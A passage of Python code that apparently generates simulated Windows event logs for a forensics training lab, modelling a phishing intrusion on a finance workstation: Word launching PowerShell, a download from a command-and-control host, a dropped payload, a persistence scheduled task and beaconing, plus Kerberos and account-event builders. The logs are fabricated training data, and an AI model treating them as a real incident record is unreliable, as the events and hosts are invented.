def ps_console(rid, time, eid, *, user=f"{DOMAIN}\\a.karimova", sid=SID_KARIMOVA, pid=7996) -> WinEvent:
    text = {40961: "PowerShell console is starting up", 40962: "PowerShell console is ready for user input"}[eid]
    return WinEvent(rid, time, PS_OPERATIONAL, PS, eid, 4, "PowerShell Console Startup", text, (), "0x0", user, sid, pid,
                    6120, 1, 4, {40961: "Start", 40962: "Stop"}[eid])


PS_VERSION = "5.1.22621.4391"
WINDOWS_POWERSHELL = "Windows PowerShell"
WINRM_OPERATIONAL = "Microsoft-Windows-WinRM/Operational"


def module_4103(rid, time, *, command, bindings, host_app, seq, pipeline=1, script="", user=f"{DOMAIN}\\a.karimova",
                sid=SID_KARIMOVA, pid=7996, host="ConsoleHost", connected_user="", runspace="") -> WinEvent:
    """PowerShell/Operational 4103 (Module Logging): one command of a pipeline and its parameter values."""
    runspace = runspace or guid("runspace", pid)[1:-1].lower()
    ctx = ("        Severity = Informational\n"
           f"        Host Name = {host}\n        Host Version = {PS_VERSION}\n        Host ID = {guid('host', pid)[1:-1].lower()}\n"
           f"        Host Application = {host_app}\n        Engine Version = {PS_VERSION}\n        Runspace ID = {runspace}\n"
           f"        Pipeline ID = {pipeline}\n        Command Name = {command}\n        Command Type = Cmdlet\n"
           f"        Script Name = {script}\n        Command Path = \n        Sequence Number = {seq}\n"
           f"        User = {user}\n        Connected User = {connected_user}\n        Shell ID = Microsoft.PowerShell\n")
    payload = f'CommandInvocation({command}): "{command}"\n' + "".join(
        f'ParameterBinding({command}): name="{n}"; value="{v}"\n' for n, v in bindings)
    msg = payload + "\n\nContext:\n" + ctx + "\n\nUser Data:\n"
    data = (("ContextInfo", ctx), ("UserData", ""), ("Payload", payload))
    return WinEvent(rid, time, PS_OPERATIONAL, PS, 4103, 4, "Executing Pipeline", msg, data, "0x0", user, sid, pid, 6188, 1,
                    106, "To be used when operation is just executing a method")


def engine_state(rid, time, eid, *, host_app, pid, engine=PS_VERSION, seq=1, host="ConsoleHost") -> WinEvent:
    """Windows PowerShell (classic) 400 engine started / 403 engine stopped. HostApplication is the command line."""
    new, prev = ("Available", "None") if eid == 400 else ("Stopped", "Available")
    host_id = guid("host", pid)[1:-1].lower()
    runspace = guid("runspace", pid)[1:-1].lower()
    details = (f"\tNewEngineState={new}\n\tPreviousEngineState={prev}\n\n\tSequenceNumber={seq}\n\n\tHostName={host}\n"
               f"\tHostVersion={engine}\n\tHostId={host_id}\n\tHostApplication={host_app}\n\tEngineVersion={engine}\n"
               f"\tRunspaceId={runspace}\n\tPipelineId=\n\tCommandName=\n\tCommandType=\n\tScriptName=\n\tCommandPath=\n"
               "\tCommandLine=")
    msg = f"Engine state is changed from {prev} to {new}. \n\nDetails: \n{details}"
    data = (("NewEngineState", new), ("PreviousEngineState", prev), ("SequenceNumber", str(seq)), ("HostName", host),
            ("HostVersion", engine), ("HostId", host_id), ("HostApplication", host_app), ("EngineVersion", engine),
            ("RunspaceId", runspace))
    return WinEvent(rid, time, WINDOWS_POWERSHELL, "PowerShell", eid, 4, "Engine Lifecycle", msg, data, "Classic",
                    "N/A", "", pid, 0, 0, 4)


def winrm_session(rid, time, *, target, pid, user=f"{DOMAIN}\\a.karimova", sid=SID_KARIMOVA) -> WinEvent:
    """WinRM/Operational 6: the client side of a WS-Management (PowerShell remoting) connection."""
    conn = f"{target}/wsman?PSVersion={PS_VERSION}"
    return WinEvent(rid, time, WINRM_OPERATIONAL, "Microsoft-Windows-WinRM", 6, 4, "WSMan Session initialize",
                    f"Creating WSMan Session. The connection string is: {conn}", (("connection", conn),), "0x4000000000000002",
                    user, sid, pid, 6244, 1, 3, "Start")


# ---------------------------------------------------------------- WS-FIN-07, 18 November 2026 (UTC; host clock UTC+04:00)

_D = "2026-11-18T"
UPD = corp.PAYLOAD["path"]

_SECURITY_EVENTS = (
    WinEvent(52090, _D + "08:29:59.104Z", "Security", "Microsoft-Windows-Eventlog", 1100, 4, "Service shutdown",
             "The event logging service has shut down.", (), "Audit Success", pid=1360, tid=2280, task_num=103),
    WinEvent(52091, _D + "08:31:01.220Z", "Security", SECURITY, 4608, 0, "Security State Change",
             "Windows is starting up.\n\nThis event is logged when LSASS.EXE starts and the auditing subsystem is initialized.",
             (), "Audit Success", pid=812, tid=836, task_num=12288),
    logon_4624(52092, _D + "08:31:03.015Z", user="SYSTEM", domain="NT AUTHORITY", sid=SID_SYSTEM, logon_id="0x3E7",
               logon_type=5, process=r"C:\Windows\System32\services.exe", elevated="%%1842", pid=0x2c4),
    special_4672(52093, _D + "08:31:03.015Z", user="SYSTEM", sid=SID_SYSTEM, logon_id="0x3E7"),
    logon_4624(52094, _D + "08:31:04.770Z", user="NETWORK SERVICE", domain="NT AUTHORITY", sid=SID_NETWORK_SERVICE,
               logon_id="0x3E4", logon_type=5, process=r"C:\Windows\System32\services.exe", elevated="%%1842", pid=0x2c4),
    special_4672(52095, _D + "08:31:04.771Z", user="NETWORK SERVICE", sid=SID_NETWORK_SERVICE, logon_id="0x3E4"),
    failed_4625(52096, _D + "08:37:40.402Z", user="a.karimova", logon_type=2),
    failed_4625(52097, _D + "08:37:52.118Z", user="a.karimova", logon_type=2),
    logon_4624(52098, _D + "08:38:05.630Z", user="a.karimova", domain=DOMAIN, sid=SID_KARIMOVA, logon_id=LOGON_KARIMOVA,
               logon_type=2, process=r"C:\Windows\System32\svchost.exe", ip="127.0.0.1", port="0", auth="Negotiate"),
    process_4688(52099, _D + "08:38:06.902Z", image=EXPLORER, pid=3896, parent=USERINIT, ppid=3712),
    process_4688(52100, _D + "08:41:15.330Z", image=OUTLOOK, pid=4410, parent=EXPLORER, ppid=3896),
    process_4688(52101, _D + "08:44:02.511Z", image=CHROME, pid=9120, parent=EXPLORER, ppid=3896),
    process_4688(52102, _D + "08:50:48.774Z", image=WORD, pid=6688, parent=OUTLOOK, ppid=4410),
    process_4688(52103, _D + "08:51:02.148Z", image=POWERSHELL, pid=7996, parent=WORD, ppid=6688),
    process_4688(52104, _D + "08:51:02.301Z", image=CONHOST, pid=8012, parent=POWERSHELL, ppid=7996),
    task_4698(52105, _D + "08:53:40.522Z", name=corp.SCHEDULED_TASK, command=r"%APPDATA%\UpdSync\upd_sync.exe"),
    process_4688(52106, _D + "08:54:58.761Z", image=UPD, pid=5212, parent=POWERSHELL, ppid=7996),
    failed_4625(52107, _D + "08:59:14.880Z", user="a.karimova", logon_type=7),
    logon_4624(52108, _D + "08:59:21.003Z", user="a.karimova", domain=DOMAIN, sid=SID_KARIMOVA, logon_id="0x3F0B9C1",
               logon_type=7, process=r"C:\Windows\System32\svchost.exe", ip="127.0.0.1", port="0"),
)

_SYSTEM_EVENTS = (
    system(18820, _D + "08:29:40.118Z", "User32", 1074, 4, "None",
           "The process C:\\Windows\\System32\\svchost.exe (WS-FIN-07) has initiated the restart of computer WS-FIN-07 on "
           "behalf of user NT AUTHORITY\\SYSTEM for the following reason: Operating System: Service pack (Planned)\n"
           " Reason Code: 0x80020010\n Shutdown Type: restart\n Comment: ",
           (("param1", r"C:\Windows\System32\svchost.exe (WS-FIN-07)"), ("param2", "WS-FIN-07"),
            ("param3", "Operating System: Service pack (Planned)"), ("param4", "0x80020010"), ("param5", "restart"),
            ("param6", ""), ("param7", "NT AUTHORITY\\SYSTEM")), user="NT AUTHORITY\\SYSTEM", sid=SID_SYSTEM, pid=1844),
    system(18821, _D + "08:29:58.560Z", "EventLog", 6006, 4, "None", "The Event log service was stopped."),
    system(18822, _D + "08:31:02.004Z", "EventLog", 6009, 4, "None",
           "Microsoft (R) Windows (R) 10.00. 22631  Multiprocessor Free.",
           (("param1", "10.00."), ("param2", "22631"), ("param3", ""), ("param4", "Multiprocessor Free"), ("param5", "3880"))),
    system(18823, _D + "08:31:02.004Z", "EventLog", 6005, 4, "None", "The Event log service was started."),
    service_state(18824, _D + "08:31:08.410Z", "Windows Update", "running"),
    service_state(18825, _D + "08:31:09.022Z", "Print Spooler", "running"),
    system(18826, _D + "08:31:12.330Z", SCM, 7000, 2, "None",
           "The CDS PrintAgent service failed to start due to the following error: \nThe system cannot find the file specified.",
           (("param1", "CDS PrintAgent"), ("param2", "%%2")), pid=812, tid=900),
    system(18827, _D + "08:31:30.000Z", "EventLog", 6013, 4, "None", "The system uptime is 31 seconds.",
           (("param1", "31"), ("param2", "60"), ("param3", "0"), ("param4", "0"), ("param5", "240"),
            ("param6", "Azerbaijan Standard Time"))),
    system(18828, _D + "08:31:40.551Z", "Microsoft-Windows-Time-Service", 35, 4, "None",
           "The time service is now synchronizing the system time with the time source DC-01.cdslab.example "
           "(ntp.d|10.20.30.47:123->10.20.10.10:123) with reference id 168432650. Current local stratum number is 4.",
           (("TimeSource", "DC-01.cdslab.example (ntp.d|10.20.30.47:123->10.20.10.10:123)"), ("ReferenceId", "168432650"),
            ("CurrentStratumNumber", "4")), user="LOCAL SERVICE", sid="S-1-5-19", pid=1772),
    system(18829, _D + "08:31:44.719Z", "Microsoft-Windows-DNS-Client", 1014, 3, "(1014)",
           "Name resolution for the name wpad.cdslab.example timed out after none of the configured DNS servers responded.",
           (("QueryName", "wpad.cdslab.example"), ("AddressLength", "128"), ("Address", "10.20.10.10")),
           user="NETWORK SERVICE", sid=SID_NETWORK_SERVICE, pid=1636),
    system(18830, _D + "08:32:05.890Z", SCM, 7040, 4, "None",
           "The start type of the Background Intelligent Transfer Service service was changed from demand start to auto start.",
           (("param1", "Background Intelligent Transfer Service"), ("param2", "demand start"), ("param3", "auto start"),
            ("param4", "BITS")), user="NT AUTHORITY\\SYSTEM", sid=SID_SYSTEM, pid=812, tid=900),
    service_state(18831, _D + "08:46:20.440Z", "WinHTTP Web Proxy Auto-Discovery Service", "running"),
    service_state(18832, _D + "08:58:03.112Z", "WinHTTP Web Proxy Auto-Discovery Service", "stopped"),
)

_APPLICATION_EVENTS = (
    application(9410, _D + "08:31:20.004Z", "Microsoft-Windows-Security-SPP", 16384, 4, "None",
                "Successfully scheduled Software Protection service for re-start at 2026-11-19T08:31:20Z. Reason: RulesEngine.",
                (("param1", "2026-11-19T08:31:20Z"), ("param2", "RulesEngine"))),
    application(9411, _D + "08:44:30.218Z", "Application Error", 1000, 2, "Application Crashing Events",
                "Faulting application name: CDSPrintAgentUI.exe, version: 2.4.1.0, time stamp: 0x6512a0c4\n"
                "Faulting module name: CDSPrintAgentUI.exe, version: 2.4.1.0, time stamp: 0x6512a0c4\n"
                "Exception code: 0xc0000005\nFault offset: 0x0000000000014a2c\nFaulting process id: 0x0x2310\n"
                "Faulting application path: C:\\Program Files\\CDS\\PrintAgent\\CDSPrintAgentUI.exe",
                (("AppName", "CDSPrintAgentUI.exe"), ("AppVersion", "2.4.1.0"), ("ExceptionCode", "c0000005"),
                 ("FaultingOffset", "0000000000014a2c"), ("AppPath", r"C:\Program Files\CDS\PrintAgent\CDSPrintAgentUI.exe"))),
    application(9412, _D + "08:44:31.002Z", "Windows Error Reporting", 1001, 4, "None",
                "Fault bucket , type 0\nEvent Name: APPCRASH\nResponse: Not available\n\nProblem signature:\n"
                "P1: CDSPrintAgentUI.exe\nP2: 2.4.1.0\nP7: c0000005\n\nThese files may be available here:\n"
                "C:\\ProgramData\\Microsoft\\Windows\\WER\\ReportArchive\\AppCrash_CDSPrintAgentUI_7c1f",
                (("EventType", "APPCRASH"), ("P1", "CDSPrintAgentUI.exe"), ("P2", "2.4.1.0"))),
)

_PS_EVENTS = (
    ps_console(3301, _D + "08:35:12.002Z", 40961, user="NT AUTHORITY\\SYSTEM", sid=SID_SYSTEM, pid=2016),
    ps_console(3302, _D + "08:35:12.410Z", 40962, user="NT AUTHORITY\\SYSTEM", sid=SID_SYSTEM, pid=2016),
    script_block(3303, _D + "08:35:12.880Z", "Get-Service -Name Spooler | Select-Object Name, Status",
                 path=r"C:\ProgramData\CDS\IT\check-spooler.ps1", level=5, user="NT AUTHORITY\\SYSTEM", sid=SID_SYSTEM, pid=2016),
    ps_console(3304, _D + "08:51:02.880Z", 40961),
    ps_console(3305, _D + "08:51:03.104Z", 40962),
    script_block(3306, _D + "08:51:05.220Z", DOWNLOAD_SCRIPT),
    script_block(3307, _D + "08:53:39.900Z", TASK_SCRIPT),
    script_block(3308, _D + "08:54:58.100Z", START_SCRIPT),
)

_SYSMON_EVENTS = (
    sysmon_process(7720, _D + "08:41:15.340Z", image=OUTLOOK, pid=4410, cmd=f'"{OUTLOOK}" ', parent=EXPLORER, ppid=3896,
                   parent_cmd=EXPLORER, desc="Microsoft Outlook", product="Microsoft Outlook", original="Outlook.exe",
                   version_text="16.0.17928.20156"),
    sysmon_process(7721, _D + "08:44:02.520Z", image=CHROME, pid=9120, cmd=f'"{CHROME}" ', parent=EXPLORER, ppid=3896,
                   parent_cmd=EXPLORER, desc="Google Chrome", product="Google Chrome", company="Google LLC",
                   original="chrome.exe", version_text="131.0.6778.86"),
    sysmon_process(7722, _D + "08:50:48.785Z", image=WORD, pid=6688,
                   cmd=f'"{WORD}" /n "{ATTACHMENT_PATH}" /o ""', parent=OUTLOOK, ppid=4410, parent_cmd=f'"{OUTLOOK}" ',
                   desc="Microsoft Word", product="Microsoft Office", original="WinWord.exe", version_text="16.0.17928.20156"),
    sysmon_process(7723, _D + "08:51:02.152Z", image=POWERSHELL, pid=7996, cmd=PS_COMMAND_LINE, parent=WORD, ppid=6688,
                   parent_cmd=f'"{WORD}" /n "{ATTACHMENT_PATH}" /o ""', desc="Windows PowerShell", original="PowerShell.EXE",
                   version_text="10.0.22621.3880 (WinBuild.160101.0800)"),
    sysmon(7724, _D + "08:51:05.912Z", 22, (
        ("RuleName", "-"), ("UtcTime", "2026-11-18 08:51:05.905"), ("ProcessGuid", guid("proc", 7996)), ("ProcessId", "7996"),
        ("QueryName", corp.C2_DOMAIN), ("QueryStatus", "0"), ("QueryResults", f"::ffff:{corp.C2_IP};"), ("Image", POWERSHELL),
        ("User", f"{DOMAIN}\\a.karimova"))),
    sysmon_network(7725, _D + "08:51:06.040Z", image=POWERSHELL, pid=7996, proto="tcp", src_port=50122, dst_ip=corp.C2_IP,
                   dst_port=80, dst_host=corp.C2_DOMAIN),
    sysmon(7726, _D + "08:51:09.318Z", 11, (
        ("RuleName", "-"), ("UtcTime", "2026-11-18 08:51:09.311"), ("ProcessGuid", guid("proc", 7996)), ("ProcessId", "7996"),
        ("Image", POWERSHELL), ("TargetFilename", UPD), ("CreationUtcTime", "2026-11-18 08:51:09.311"),
        ("User", f"{DOMAIN}\\a.karimova"))),
    sysmon_process(7727, _D + "08:54:58.770Z", image=UPD, pid=5212, cmd=f'"{UPD}" ', parent=POWERSHELL, ppid=7996,
                   parent_cmd=PS_COMMAND_LINE, desc="-", product="-", company="-", original="-", version_text="-",
                   cwd=r"C:\Users\a.karimova\Documents\\", hashes=corp.PAYLOAD["sha256"].upper()),
    *(sysmon_network(7728 + i, _D + t, image=UPD, pid=5212, proto="tcp", src_port=50140 + i, dst_ip=corp.C2_IP, dst_port=443)
      for i, t in enumerate(("08:55:00.104Z", "08:56:00.233Z", "08:57:00.198Z", "08:58:00.260Z"))),
)

WS_FIN_07_LOGS = (
    WinLog("Application", "Windows Logs", "Administrative", LOGS_DIR + r"\Application.evtx", 20480, 6212, "overwrite",
           oldest="2026-10-02T06:11:40Z", records=18233),
    WinLog("Security", "Windows Logs", "Administrative", LOGS_DIR + r"\Security.evtx", 20480, 20480, "overwrite",
           oldest="2026-11-16T17:04:12Z", records=41862),
    WinLog("Setup", "Windows Logs", "Operational", LOGS_DIR + r"\Setup.evtx", 1028, 68, "overwrite",
           oldest="2026-09-14T10:02:55Z", records=41),
    WinLog("System", "Windows Logs", "Administrative", LOGS_DIR + r"\System.evtx", 20480, 9348, "overwrite",
           oldest="2026-09-14T10:02:55Z", records=18833),
    WinLog("ForwardedEvents", "Windows Logs", "Operational", LOGS_DIR + r"\ForwardedEvents.evtx", 20480, 68, "overwrite"),
    WinLog(PS_OPERATIONAL, "Applications and Services Logs", "Operational",
           LOGS_DIR + r"\Microsoft-Windows-PowerShell%4Operational.evtx", 15360, 4100, "overwrite",
           oldest="2026-10-20T05:40:02Z", records=2208),
    WinLog(SYSMON_OPERATIONAL, "Applications and Services Logs", "Operational",
           LOGS_DIR + r"\Microsoft-Windows-Sysmon%4Operational.evtx", 65536, 31200, "overwrite",
           oldest="2026-11-09T12:15:30Z", records=61320),
    WinLog(TASK_OPERATIONAL, "Applications and Services Logs", "Operational",
           LOGS_DIR + r"\Microsoft-Windows-TaskScheduler%4Operational.evtx", 10240, 68, "overwrite", enabled=False),
)

WS_FIN_07 = EventSet(
    computer=FQDN, utc_offset=240, tz_name="(UTC+04:00) Baku",
    logs=WS_FIN_07_LOGS,
    events=tuple(sorted(_SECURITY_EVENTS + _SYSTEM_EVENTS + _APPLICATION_EVENTS + _PS_EVENTS + _SYSMON_EVENTS,
                        key=lambda e: e.time)),
    note="WS-FIN-07 (Finance, a.karimova), 18.11.2026, 08:29–08:59 UTC aralığı. Log fayllarında daha çox hadisə var; "
         "simulyator yalnız bu yarım saatı göstərir.",
)


# ---------------------------------------------------------------- Account management, lockout and DC authentication (W3, W4)

DN_BASE = "DC=cdslab,DC=example"
_UAC_TEXT = {"0x15": "\n\t\tAccount Disabled\n\t\t'Password Not Required' - Enabled\n\t\t'Normal Account' - Enabled",
             "0x10": "\n\t\t'Account Disabled' - Disabled\n\t\t'Password Not Required' - Disabled",
             "0x11": "\n\t\tAccount Disabled"}
_ATTR_ROWS = (("SamAccountName", "SAM Account Name"), ("DisplayName", "Display Name"), ("UserPrincipalName", "User Principal Name"),
              ("HomeDirectory", "Home Directory"), ("HomePath", "Home Drive"), ("ScriptPath", "Script Path"),
              ("ProfilePath", "Profile Path"), ("UserWorkstations", "User Workstations"), ("PasswordLastSet", "Password Last Set"),
              ("AccountExpires", "Account Expires"), ("PrimaryGroupId", "Primary Group ID"),
              ("AllowedToDelegateTo", "AllowedToDelegateTo"), ("OldUacValue", "Old UAC Value"), ("NewUacValue", "New UAC Value"),
              ("UserAccountControl", "User Account Control"), ("UserParameters", "User Parameters"), ("SidHistory", "SID History"),
              ("LogonHours", "Logon Hours"))


def _target(sid, user, domain=DOMAIN, title="Target Account"):
    return f"{title}:\n\tSecurity ID:\t\t{_who(sid, user, domain)}\n\tAccount Name:\t\t{user}\n\tAccount Domain:\t\t{domain}"


def _acct(rid, time, eid, task, task_num, msg, data, *, failure=False, tid=5120):
    return WinEvent(rid, time, "Security", SECURITY, eid, 0, task, msg, data, "Audit Failure" if failure else "Audit Success",
                    pid=788, tid=tid, task_num=task_num)


def _attrs(values: dict[str, str]) -> tuple[tuple[str, str], ...]:
    return tuple((k, values.get(k, "-")) for k, _ in _ATTR_ROWS)


def _attr_text(values: dict[str, str]) -> str:
    rows = []
    for k, label in _ATTR_ROWS:
        v = values.get(k, "-")
        if k == "UserAccountControl" and v != "-":
            v = _UAC_TEXT.get(values.get("NewUacValue", ""), v)
        rows.append(f"\t{label}:\t{v}")
    return "\n".join(rows)


def _subj_data(admin):
    sid, user, logon_id = admin
    return (("SubjectUserSid", sid), ("SubjectUserName", user), ("SubjectDomainName", DOMAIN), ("SubjectLogonId", logon_id))


def user_4720(rid, time, *, admin, user, sid, display, upn) -> WinEvent:
    """4720: a user account was created (ADUC creates it disabled, with 'password not required', then sets both)."""
    attrs = {"SamAccountName": user, "DisplayName": display, "UserPrincipalName": upn, "PasswordLastSet": "%%1794",
             "AccountExpires": "%%1794", "PrimaryGroupId": "513", "OldUacValue": "0x0", "NewUacValue": "0x15",
             "UserAccountControl": "\n\t\t%%2080\n\t\t%%2082\n\t\t%%2084", "SidHistory": "-", "LogonHours": "%%1793"}
    data = (("TargetUserName", user), ("TargetDomainName", DOMAIN), ("TargetSid", sid)) + _subj_data(admin) + \
           (("PrivilegeList", "-"),) + _attrs(attrs)
    shown = dict(attrs, PasswordLastSet="<never>", AccountExpires="<never>", LogonHours="All")
    msg = ("A user account was created.\n\n" + _subject(admin[0], admin[1], DOMAIN, admin[2]) + "\n\n" +
           _target(sid, user, title="New Account") + "\n\nAttributes:\n" + _attr_text(shown) +
           "\n\nAdditional Information:\n\tPrivileges\t\t-")
    return _acct(rid, time, 4720, "User Account Management", 13824, msg, data)


def user_4738(rid, time, *, admin, user, sid, changed: dict[str, str]) -> WinEvent:
    """4738: a user account was changed. Only the changed attributes have a value; the rest are '-'."""
    data = (("Dummy", "-"), ("TargetUserName", user), ("TargetDomainName", DOMAIN), ("TargetSid", sid)) + _subj_data(admin) + \
           (("PrivilegeList", "-"),) + _attrs(changed)
    msg = ("A user account was changed.\n\n" + _subject(admin[0], admin[1], DOMAIN, admin[2]) + "\n\n" + _target(sid, user) +
           "\n\nChanged Attributes:\n" + _attr_text(changed) + "\n\nAdditional Information:\n\tPrivileges:\t\t-")
    return _acct(rid, time, 4738, "User Account Management", 13824, msg, data)


_SIMPLE = {4722: "A user account was enabled.", 4725: "A user account was disabled.", 4726: "A user account was deleted.",
           4767: "A user account was unlocked.", 4723: "An attempt was made to change an account's password.",
           4724: "An attempt was made to reset an account's password."}


def user_simple(rid, time, eid, *, admin, user, sid, failure=False) -> WinEvent:
    """4722 enabled, 4725 disabled, 4726 deleted, 4767 unlocked, 4723 password change, 4724 password reset."""
    data = (("TargetUserName", user), ("TargetDomainName", DOMAIN), ("TargetSid", sid)) + _subj_data(admin)
    tail = ""
    if eid in (4723, 4724, 4726):
        data += (("PrivilegeList", "-"),)
        tail = "\n\nAdditional Information:\n\tPrivileges\t\t-"
    msg = _SIMPLE[eid] + "\n\n" + _subject(admin[0], admin[1], DOMAIN, admin[2]) + "\n\n" + _target(sid, user) + tail
    return _acct(rid, time, eid, "User Account Management", 13824, msg, data, failure=failure)


_GROUP = {4728: ("A member was added to a security-enabled global group.", "Member"),
          4729: ("A member was removed from a security-enabled global group.", "Member"),
          4732: ("A member was added to a security-enabled local group.", "Member"),
          4733: ("A member was removed from a security-enabled local group.", "Member"),
          4756: ("A member was added to a security-enabled universal group.", "Member"),
          4757: ("A member was removed from a security-enabled universal group.", "Member")}


def group_member(rid, time, eid, *, admin, member, member_dn, member_sid, group, group_sid, group_domain=DOMAIN) -> WinEvent:
    """4728/4729 (global), 4732/4733 (local / domain local), 4756/4757 (universal). MemberName is a DN in AD."""
    title, _ = _GROUP[eid]
    data = (("MemberName", member_dn), ("MemberSid", member_sid), ("TargetUserName", group), ("TargetDomainName", group_domain),
            ("TargetSid", group_sid)) + _subj_data(admin) + (("PrivilegeList", "-"),)
    msg = (title + "\n\n" + _subject(admin[0], admin[1], DOMAIN, admin[2]) + "\n\n"
           f"Member:\n\tSecurity ID:\t\t{DOMAIN}\\{member}\n\tAccount Name:\t\t{member_dn}\n\n"
           f"Group:\n\tSecurity ID:\t\t{group_domain}\\{group}\n\tGroup Name:\t\t{group}\n\tGroup Domain:\t\t{group_domain}\n\n"
           "Additional Information:\n\tPrivileges:\t\t-")
    return _acct(rid, time, eid, "Security Group Management", 13826, msg, data)


def lockout_4740(rid, time, *, user, sid, caller, dc="DC-01") -> WinEvent:
    """4740 is written on the PDC emulator. The caller computer is stored in TargetDomainName; it is often empty when the
    bad passwords came through Kerberos."""
    data = (("TargetUserName", user), ("TargetDomainName", caller), ("TargetSid", sid), ("SubjectUserSid", SID_SYSTEM),
            ("SubjectUserName", f"{dc}$"), ("SubjectDomainName", DOMAIN), ("SubjectLogonId", "0x3E7"))
    msg = ("A user account was locked out.\n\n" + _subject(SID_SYSTEM, f"{dc}$", DOMAIN, "0x3E7") + "\n\n"
           f"Account That Was Locked Out:\n\tSecurity ID:\t\t{DOMAIN}\\{user}\n\tAccount Name:\t\t{user}\n\n"
           f"Additional Information:\n\tCaller Computer Name:\t{caller}")
    return _acct(rid, time, 4740, "User Account Management", 13824, msg, data)


KERBEROS_FAILURE = {"0x18": "KDC_ERR_PREAUTH_FAILED", "0x12": "KDC_ERR_CLIENT_REVOKED", "0x6": "KDC_ERR_C_PRINCIPAL_UNKNOWN",
                    "0x17": "KDC_ERR_KEY_EXPIRED", "0x25": "KRB_AP_ERR_SKEW"}


def kerberos_4771(rid, time, *, user, sid, ip, port, status="0x18", realm="CDSLAB") -> WinEvent:
    data = (("TargetUserName", user), ("TargetSid", sid), ("ServiceName", f"krbtgt/{realm}"), ("TicketOptions", "0x40810010"),
            ("Status", status), ("PreAuthType", "2"), ("IpAddress", f"::ffff:{ip}"), ("IpPort", str(port)),
            ("CertIssuerName", ""), ("CertSerialNumber", ""), ("CertThumbprint", ""))
    msg = ("Kerberos pre-authentication failed.\n\n"
           f"Account Information:\n\tSecurity ID:\t\t{DOMAIN}\\{user}\n\tAccount Name:\t\t{user}\n\n"
           f"Service Information:\n\tService Name:\t\tkrbtgt/{realm}\n\n"
           f"Network Information:\n\tClient Address:\t\t::ffff:{ip}\n\tClient Port:\t\t{port}\n\n"
           f"Additional Information:\n\tTicket Options:\t\t0x40810010\n\tFailure Code:\t\t{status}\n\tPre-Authentication Type:\t2\n\n"
           "Certificate Information:\n\tCertificate Issuer Name:\t\t\n\tCertificate Serial Number:\t\n\tCertificate Thumbprint:\t\t\n\n"
           "Certificate information is only provided if a certificate was used for pre-authentication.")
    return WinEvent(rid, time, "Security", SECURITY, 4771, 0, "Kerberos Authentication Service", msg, data, "Audit Failure",
                    pid=788, tid=6244, task_num=14339)


def ntlm_4776(rid, time, *, user, workstation, status="0x0") -> WinEvent:
    data = (("PackageName", "MICROSOFT_AUTHENTICATION_PACKAGE_V1_0"), ("TargetUserName", user), ("Workstation", workstation),
            ("Status", status))
    msg = ("The computer attempted to validate the credentials for an account.\n\n"
           "Authentication Package:\tMICROSOFT_AUTHENTICATION_PACKAGE_V1_0\n"
           f"Logon Account:\t{user}\nSource Workstation:\t{workstation}\nError Code:\t{status}")
    return WinEvent(rid, time, "Security", SECURITY, 4776, 0, "Credential Validation", msg, data,
                    "Audit Success" if status == "0x0" else "Audit Failure", pid=788, tid=6244, task_num=14336)


ENC_TYPE = {"0x1": "DES-CBC-CRC", "0x3": "DES-CBC-MD5", "0x11": "AES128-CTS-HMAC-SHA1-96", "0x12": "AES256-CTS-HMAC-SHA1-96",
            "0x17": "RC4-HMAC", "0x18": "RC4-HMAC-EXP", "0xffffffff": "-"}
REALM = "CDSLAB.EXAMPLE"


def kerberos_4768(rid, time, *, user, sid, ip, port, status="0x0", enc="0x12", preauth="2", options="0x40810010") -> WinEvent:
    """4768: TGT requested (AS exchange). A failure (e.g. 0x6 unknown user) has a NULL SID, no encryption type and no
    pre-authentication type; pre-authentication type 0 means the account does not require Kerberos pre-authentication."""
    ok = status == "0x0"
    sid_ = sid if ok else "S-1-0-0"
    data = (("TargetUserName", user), ("TargetDomainName", REALM), ("TargetSid", sid_), ("ServiceName", "krbtgt"),
            ("ServiceSid", "S-1-5-21-3623811015-3361044348-30300820-502" if ok else "S-1-0-0"), ("TicketOptions", options),
            ("Status", status), ("TicketEncryptionType", enc if ok else "0xffffffff"), ("PreAuthType", preauth if ok else "-"),
            ("IpAddress", f"::ffff:{ip}"), ("IpPort", str(port)), ("CertIssuerName", ""), ("CertSerialNumber", ""),
            ("CertThumbprint", ""))
    msg = ("A Kerberos authentication ticket (TGT) was requested.\n\n"
           f"Account Information:\n\tAccount Name:\t\t{user}\n\tSupplied Realm Name:\t{REALM}\n"
           f"\tUser ID:\t\t\t{DOMAIN + chr(92) + user if ok else 'NULL SID'}\n\n"
           f"Service Information:\n\tService Name:\t\tkrbtgt\n\tService ID:\t\t{DOMAIN + chr(92) + 'krbtgt' if ok else 'NULL SID'}\n\n"
           f"Network Information:\n\tClient Address:\t\t::ffff:{ip}\n\tClient Port:\t\t{port}\n\n"
           f"Additional Information:\n\tTicket Options:\t\t{options}\n\tResult Code:\t\t{status}\n"
           f"\tTicket Encryption Type:\t{enc if ok else '0xFFFFFFFF'}\n\tPre-Authentication Type:\t{preauth if ok else '-'}\n\n"
           "Certificate Information:\n\tCertificate Issuer Name:\t\t\n\tCertificate Serial Number:\t\n\tCertificate Thumbprint:\t\t\n\n"
           "Certificate information is only provided if a certificate was used for pre-authentication.\n\n"
           "Pre-authentication types, ticket options, encryption types and result codes are defined in RFC 4120.")
    return WinEvent(rid, time, "Security", SECURITY, 4768, 0, "Kerberos Authentication Service", msg, data,
                    "Audit Success" if ok else "Audit Failure", pid=788, tid=6244, task_num=14339)


def kerberos_4769(rid, time, *, user, service, service_sid, ip, port, enc="0x12", options="0x40810000", status="0x0") -> WinEvent:
    """4769: service ticket requested (TGS exchange). Service Name is the account that owns the SPN, not the SPN itself."""
    logon_guid = guid("tgs", user, rid)
    data = (("TargetUserName", f"{user}@{REALM}"), ("TargetDomainName", REALM), ("ServiceName", service),
            ("ServiceSid", service_sid), ("TicketOptions", options), ("TicketEncryptionType", enc), ("IpAddress", f"::ffff:{ip}"),
            ("IpPort", str(port)), ("Status", status), ("LogonGuid", logon_guid), ("TransmittedServices", "-"))
    msg = ("A Kerberos service ticket was requested.\n\n"
           f"Account Information:\n\tAccount Name:\t\t{user}@{REALM}\n\tAccount Domain:\t\t{REALM}\n\tLogon GUID:\t\t{logon_guid}\n\n"
           f"Service Information:\n\tService Name:\t\t{service}\n\tService ID:\t\t{DOMAIN}\\{service}\n\n"
           f"Network Information:\n\tClient Address:\t\t::ffff:{ip}\n\tClient Port:\t\t{port}\n\n"
           f"Additional Information:\n\tTicket Options:\t\t{options}\n\tTicket Encryption Type:\t{enc}\n\tFailure Code:\t\t{status}\n"
           "\tTransited Services:\t-\n\n"
           "This event is generated every time access is requested to a resource such as a computer or a Windows service. "
           "The service name indicates the resource to which access was requested.")
    return WinEvent(rid, time, "Security", SECURITY, 4769, 0, "Kerberos Service Ticket Operations", msg, data,
